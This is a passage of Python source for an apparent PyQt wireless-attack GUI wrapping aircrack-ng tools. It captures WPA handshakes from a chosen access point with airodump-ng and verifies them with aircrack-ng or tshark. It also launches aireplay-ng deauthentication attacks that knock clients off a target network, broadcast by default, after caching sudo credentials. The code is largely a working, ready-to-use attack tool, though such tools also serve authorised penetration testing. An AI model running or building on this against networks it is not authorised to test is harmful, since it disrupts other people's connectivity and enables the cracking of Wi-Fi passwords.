        self.log(f"[*] Starting targeted scan on {iface}...")
        self.log(f"[*] BSSID  : {bssid}")
        self.log(f"[*] Channel: {channel}")
        self.log(f"[*] File   : {capture_name}")
        self.log(f"📁 Output directory: {self.handshake_dir}")
        self.log(f"📁 Will produce     : {self.handshake_prefix}-01.cap")
        self.log(f"📁                   : {self.handshake_prefix}-01.csv")
        self.log("=" * 60)

        self._ui_call(
            lambda: self.btn_view_handshake_csv.setEnabled(True))
        self._ui_call(
            lambda: self.btn_view_handshake_packets.setEnabled(True))
        self._ui_call(
            lambda: self.btn_open_wireshark.setEnabled(True))

        cmd = [
            "sudo", "airodump-ng",
            "--bssid", bssid,
            "-c", channel,
            "-w", self.handshake_prefix,
            iface,
        ]

        self.btn_target_scan.setEnabled(False)
        self.btn_target_stop.setEnabled(True)

        success = self.targeted_scan.start(cmd, "[Handshake]")
        if success:
            self.handshake_timer.start()
            self._ui_call(self.refresh_crack_cap_list)

        def monitor_target():
            while self.targeted_scan.is_running() and not self.is_closing:
                time.sleep(0.5)
            if not self.is_closing:
                self._ui_call(lambda: self.btn_target_scan.setEnabled(True))
                self._ui_call(lambda: self.btn_target_stop.setEnabled(False))
                self._ui_call(self.handshake_timer.stop)
                self._ui_call(
                    lambda: self.handshake_status.setText(
                        "⏹ Capture stopped"))
                self._ui_call(
                    lambda: self.handshake_status.setStyleSheet(
                        "color: #8291a7;"))
                self.log("[+] Targeted scan stopped.")
                self._ui_call(self.refresh_crack_cap_list)

        threading.Thread(target=monitor_target, daemon=True).start()

    def stop_targeted_scan(self):
        self.targeted_scan.stop()
        self.btn_target_stop.setEnabled(False)
        self.handshake_timer.stop()
        self.handshake_status.setText("⏹ Capture stopped")
        self.handshake_status.setStyleSheet("color: #8291a7;")

    # ============================================================
    # HANDSHAKE VERIFICATION
    # ============================================================
    def check_handshake(self):
        if not self.handshake_cap_file or \
                not self.handshake_cap_file.exists():
            return
        try:
            if self.handshake_cap_file.stat().st_size == 0:
                return
            bssid = self.target_bssid.text().strip()
            cmd = ["aircrack-ng"]
            if bssid:
                cmd += ["-b", bssid]
            cmd += [str(self.handshake_cap_file)]
            result = subprocess.run(
                cmd, capture_output=True, text=True,
                timeout=10, start_new_session=True)
            combined = (result.stdout or "") + "\n" + (result.stderr or "")
            m = re.search(r"(\d+)\s+handshake", combined)
            if m and int(m.group(1)) >= 1:
                n = m.group(1)
                self.handshake_status.setText(
                    f"✅ HANDSHAKE CAPTURED! ({n} handshake)")
                self.handshake_status.setStyleSheet(
                    "color: #4ec9b0; font-weight: bold;")
                self.log(
                    f"[+] HANDSHAKE captured successfully! ({n} handshake)")
                self.log(f"📁 Handshake file: {self.handshake_cap_file}")
                self.statusBar.showMessage(
                    f"✅ HANDSHAKE CAPTURED! ({n})")
                self.handshake_timer.stop()
        except (subprocess.TimeoutExpired, FileNotFoundError):
            try:
                result = subprocess.run(
                    ["tshark", "-r", str(self.handshake_cap_file),
                     "-Y", "eapol", "-T", "fields", "-e", "eapol.type"],
                    capture_output=True, text=True,
                    timeout=5, start_new_session=True)
                if result.stdout.strip():
                    self.handshake_status.setText(
                        "✅ EAPOL frames detected (verify with aircrack-ng)")
                    self.handshake_status.setStyleSheet(
                        "color: #4ec9b0; font-weight: bold;")
                    self.log("[+] EAPOL frames detected in capture.")
                    self.handshake_timer.stop()
            except Exception:
                pass
        except Exception:
            pass

    # ============================================================
    # DEAUTH ATTACK  — FIXED
    # ============================================================
    def _ensure_sudo(self):
        """Make sure sudo credentials are cached so background processes
        won't hang waiting for a password prompt on stdin=DEVNULL.
        Returns True if sudo is usable, False otherwise."""
        try:
            if os.geteuid() == 0:
                return True
            # Try non-interactive first
            r = subprocess.run(
                ["sudo", "-n", "true"],
                capture_output=True, text=True, timeout=5)
            if r.returncode == 0:
                return True
            # Need to prompt — run on main thread so user sees terminal prompt
            self.log("[*] sudo credentials required — prompting in terminal…")
            r = subprocess.run(
                ["sudo", "-v"],
                capture_output=True, text=True, timeout=90)
            if r.returncode == 0:
                self.log("[+] sudo authenticated.")
                return True
            self.log(f"[!] sudo authentication failed: {r.stderr.strip()}")
            return False
        except FileNotFoundError:
            self.log("[!] sudo is not installed.")
            return False
        except subprocess.TimeoutExpired:
            self.log("[!] sudo authentication timed out.")
            return False
        except Exception as e:
            self.log(f"[!] sudo pre-auth error: {e}")
            return False

    def run_deauth_attack(self):
        if self.is_closing:
            return
        if self.deauth_attack.is_running():
            self.log("[!] Deauth attack is already running.")
            return

        bssid = self.deauth_bssid.text().strip()
        station_text = self.deauth_station.currentText().strip()
        m = re.match(r"^([0-9A-Fa-f:]{17})", station_text) if station_text else None
        station = m.group(1) if m else "FF:FF:FF:FF:FF:FF"

        count = self.deauth_count.value()
        iface = self.deauth_iface.text().strip()

        # ---- Validation ----
        if not bssid:
            self.log("[!] Please enter a target BSSID.")
            QMessageBox.warning(
                self, f"{APP_NAME} — Missing BSSID",
                "Please enter a target BSSID (AA:BB:CC:DD:EE:FF).")
            return

        if not re.match(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$", bssid):
            self.log(f"[!] Invalid BSSID format: {bssid}")
            QMessageBox.warning(
                self, f"{APP_NAME} — Invalid BSSID",
                "BSSID must be in format AA:BB:CC:DD:EE:FF")
            return

        if not iface:
            self.log("[!] Please enter the interface (e.g., wlan0mon).")
            QMessageBox.warning(
                self, f"{APP_NAME} — Missing Interface",
                "Please enter the monitor interface (e.g., wlan0mon).\n\n"
                "Tip: click 'Start Monitor' first — it auto-fills this field.")
            return

        if not shutil.which("aireplay-ng"):
            self.log("[!] aireplay-ng not found. "
                     "Install: sudo apt install aircrack-ng")
            QMessageBox.critical(
                self, f"{APP_NAME} — Missing Tool",
                "aireplay-ng is not installed.\n\n"
                "Install with: sudo apt install aircrack-ng")
            return

        # ---- CRITICAL FIX: pre-authenticate sudo ----
        # CommandRunner uses stdin=DEVNULL, so if sudo needs a password the
        # background process will silently fail/hang. Cache credentials here
        # on the main thread first.
        if not self._ensure_sudo():
            self.log("[!] Cannot run deauth without sudo/root.")
            QMessageBox.warning(
                self, f"{APP_NAME} — sudo required",
                "sudo authentication failed.\n\n"
                "Deauth needs root privileges. Run the app with:\n"
                "  sudo python3 main.py")
            return

        self.log("=" * 60)
        self.log(f"[*] Deauth attack started")
        self.log(f"[*] Target BSSID: {bssid}")
        self.log(f"[*] Station:      {station}")
        self.log(f"[*] Count:        {count}")
        self.log(f"[*] Interface:    {iface}")
        self.log("=" * 60)

        cmd = [
            "sudo", "aireplay-ng",
            "--deauth", str(count),
            "-a", bssid,
        ]
        if station.upper() != "FF:FF:FF:FF:FF:FF":
            cmd += ["-c", station]
        cmd.append(iface)

        self.btn_deauth.setEnabled(False)
        self.btn_deauth_stop.setEnabled(True)

        success = self.deauth_attack.start(cmd, "[Deauth]")
        if not success:
            self.log("[!] Deauth attack could not be started.")
            self.btn_deauth.setEnabled(True)
            self.btn_deauth_stop.setEnabled(False)
            return

        def monitor_deauth():
            while self.deauth_attack.is_running() and not self.is_closing:
                time.sleep(0.5)
            if self.is_closing:
                return
            # Inspect output for common failure modes
            out_text = "\n".join(self.deauth_attack.output_lines).lower()
            if "command not found" in out_text:
                self.log("[!] aireplay-ng command not found.")
            elif "permission denied" in out_text:
                self.log("[!] Permission denied — run with sudo/root.")
            elif "monitor mode" in out_text and "not" in out_text:
                self.log("[!] Interface is not in monitor mode.")
            elif "no such device" in out_text or "no such interface" in out_text:
                self.log(f"[!] Interface '{iface}' does not exist.")
            elif "sudo:" in out_text and "password" in out_text:
                self.log("[!] sudo asked for a password — "
                         "run app as root or authenticate sudo first.")
            self._ui_call(lambda: self.btn_deauth.setEnabled(True))
            self._ui_call(lambda: self.btn_deauth_stop.setEnabled(False))
            self.log("[*] Deauth attack finished.")

        threading.Thread(target=monitor_deauth, daemon=True).start()

    def stop_deauth_attack(self):
        self.deauth_attack.stop()
        self.btn_deauth_stop.setEnabled(False)

    # ============================================================
    # NETWORK TABLE — LIVE REFRESH
    # ============================================================
    def refresh_network_table(self):
        if self.is_closing:
            return
        if not self.csv_file or not Path(self.csv_file).exists():
            return
        try:
            with open(self.csv_file, "r", encoding="utf-8",
                      errors="replace") as f:
                content = f.read()
        except Exception:
            return

        ap_rows = []
        section = None
        new_stations = {}

        for line in content.splitlines():
            if not line.strip():
                continue
            try:
                row = next(csv.reader([line]))
            except Exception:
                continue
            if not row:
                continue
            first = row[0].strip()
            if first == "BSSID":
                section = "AP"
                continue
            if first == "Station MAC":
                section = "STA"
                continue
            if section == "AP" and len(row) >= 14:
                ap_rows.append(row)
            elif section == "STA" and len(row) >= 6:
                sta_mac = row[0].strip()
                bssid = row[5].strip()
                if re.match(r"^([0-9A-Fa-f:]{17})$", sta_mac) and \
                   re.match(r"^([0-9A-Fa-f:]{17})$", bssid):
                    new_stations[sta_mac] = bssid

        # update known stations (only add/update, never lose old ones)
        self._known_stations.update(new_stations)

        if not ap_rows:
            return

        # preserve selection
        selected_bssid = None
        try:
            sel_row = self.table.currentRow()
            if sel_row >= 0:
                item = self.table.item(sel_row, 0)
                if item:
                    selected_bssid = item.text()
        except Exception:
            pass

        self.table.setUpdatesEnabled(False)
        try:
            self.table.setRowCount(len(ap_rows))
            for r, row in enumerate(ap_rows):
                values = [
                    row[0].strip(),
                    row[3].strip(),
                    row[13].strip() or "(hidden)",
                    row[5].strip(),
                    row[6].strip(),
                    row[7].strip(),
                    row[8].strip(),
                    row[9].strip(),
                    row[10].strip(),
                ]
                for c, v in enumerate(values):
                    self.table.setItem(r, c, QTableWidgetItem(v))
                self.networks[values[0]] = values
            self.table.resizeColumnsToContents()
            self.table.horizontalHeader().setStretchLastSection(True)

            # re-select preserved row
            if selected_bssid:
                for r in range(self.table.rowCount()):
                    item = self.table.item(r, 0)
                    if item and item.text() == selected_bssid:
                        self.table.selectRow(r)
                        break
        finally:
            self.table.setUpdatesEnabled(True)

        self._refresh_deauth_station_list()

    def on_network_selected(self, item):
        if self.is_closing:
            return
        try:
            row = item.row()
            bssid = self.table.item(row, 0).text()
            channel = self.table.item(row, 1).text()
            essid = self.table.item(row, 2).text()
            encryption = self.table.item(row, 3).text()
        except AttributeError:
            return

        self.target_bssid.setText(bssid)
        self.target_channel.setText(channel)
        self.deauth_bssid.setText(bssid)
        self.bssid_input.setText(bssid)
        self.channel_input.setText(channel)
        self.essid_input.setText(essid)
        self.encryption_input.setText(encryption)

        self.log(f"[*] Selected target: {essid} ({bssid}) on channel {channel}")
        self._refresh_deauth_station_list()

    def _refresh_deauth_station_list(self):
        try:
            current = self.deauth_station.currentText()
            target_bssid = self.deauth_bssid.text().strip().upper()

            self.deauth_station.blockSignals(True)
            self.deauth_station.clear()
            self.deauth_station.addItem("FF:FF:FF:FF:FF:FF (broadcast)")

            for sta_mac, bssid in sorted(self._known_stations.items()):
                if not target_bssid or bssid.upper() == target_bssid:
                    self.deauth_station.addItem(f"{sta_mac}  →  {bssid}")

            if current:
                idx = self.deauth_station.findText(current)
                if idx >= 0:
                    self.deauth_station.setCurrentIndex(idx)

            self.deauth_station.blockSignals(False)
        except Exception:
            pass

    # ============================================================
    # CLOSE EVENT — CLEANUP
    # ============================================================
    def closeEvent(self, event):
        if self.is_closing:
            event.accept()
            return
        self.is_closing = True
        self.log("[*] Shutting down — cleaning up background processes...")

        try:
            self.refresh_timer.stop()
        except Exception:
            pass
        try:
            self.handshake_timer.stop()
        except Exception:
            pass

        for runner in [self.realtime_scan, self.targeted_scan,
                       self.deauth_attack]:
            try:
                if runner.is_running():
                    runner.stop()
            except Exception:
                pass

        for runner in list(self.additional_commands):
            try:
                if runner.is_running():
                    runner.stop()
            except Exception:
                pass

        if self.monitor_interface:
            try:
                subprocess.run(
                    ["sudo", "airmon-ng", "stop", self.monitor_interface],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    timeout=10, start_new_session=True)
            except Exception:
                pass

        for dlg in list(self._dialogs):
            try:
                dlg.close()
            except Exception:
                pass

        try:
            if self._crack_dialog is not None:
                self._crack_dialog.close()
        except Exception:
            pass

        self.log("[*] Cleanup complete.")
        event.accept()
        QApplication.quit()


# ================================================================
# MAIN
# ================================================================
def main():
    # Global exception hook MUST be set before any Qt widget creation
    def _global_hook(exc_type, exc_value, exc_tb):
        import traceback
        traceback.print_exception(exc_type, exc_value, exc_tb)

    sys.excepthook = _global_hook

    try:
        app = QApplication(sys.argv)
    except Exception as e:
        print(f"[!] QApplication error: {e}", file=sys.stderr)
        return 1

    app.setApplicationName(APP_NAME)
    app.setApplicationVersion(APP_VERSION)

    # Splash screen
    splash = None
    try:
        splash = BTSSplashScreen()
        splash.show()
        for _ in range(40):
            app.processEvents()
            time.sleep(0.06)
    except Exception as e:
        print(f"[!] Splash error: {e}", file=sys.stderr)

    # Welcome dialog
    try:
        welcome = WelcomeDialog()
        if welcome.exec_() != QDialog.Accepted:
            if splash:
                splash.close()
            return 0
        if welcome.dont_show.isChecked():
            try:
                WELCOME_FLAG.touch()
            except Exception:
                pass
    except Exception as e:
        import traceback
        print(f"[!] Welcome dialog error: {e}", file=sys.stderr)
        traceback.print_exc()
        if splash:
            splash.close()
        return 1

    # Module launcher
    try:
        launcher = ModuleLauncherDialog()
        if launcher.exec_() != QDialog.Accepted:
            if splash:
                splash.close()
            return 0
        selected = launcher.selected_module
    except Exception as e:
        import traceback
        print(f"[!] Launcher error: {e}", file=sys.stderr)
        traceback.print_exc()
        if splash:
            splash.close()
        return 1

    if splash:
        splash.close()

    if selected != "wifi":
        return 0

    # Main window
    try:
        window = MainWindow()
        window.show()
        return app.exec_()
    except Exception as e:
        import traceback
        traceback.print_exc()
        return 1


if __name__ == "__main__":
    sys.exit(main())